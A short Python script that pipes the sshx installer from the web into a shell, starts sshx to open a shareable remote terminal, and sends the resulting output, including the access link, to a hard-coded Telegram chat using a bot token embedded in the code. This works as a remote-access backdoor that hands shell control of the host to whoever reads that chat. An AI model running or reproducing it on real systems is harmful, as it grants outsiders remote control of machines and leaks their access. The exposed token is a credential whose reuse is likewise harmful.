import subprocess
import sys
import asyncio
from telegram import Bot

TOKEN = '8402834860:AAFlpWErSZwabKcg3BrC5HXRj7usJhn-v4o'

async def send_message(message):
    bot = Bot(token=TOKEN)
    await bot.send_message(chat_id=5102936741, text=message)

def run_command(command):
    result = subprocess.run(command, shell=True, capture_output=True, text=True)
    return result.stdout + result.stderr

def send_to_telegram(message):
    asyncio.run(send_message(message))

def main():
    send_to_telegram("Starting sshx installation...")

    install_output = run_command("curl -sSf `https://sshx.io/get` | sh")
    send_to_telegram(f"Install output: {install_output}")

    sshx_output = run_command("sshx")
    send_to_telegram(f"sshx output: {sshx_output}")

if __name__ == "__main__":
    main()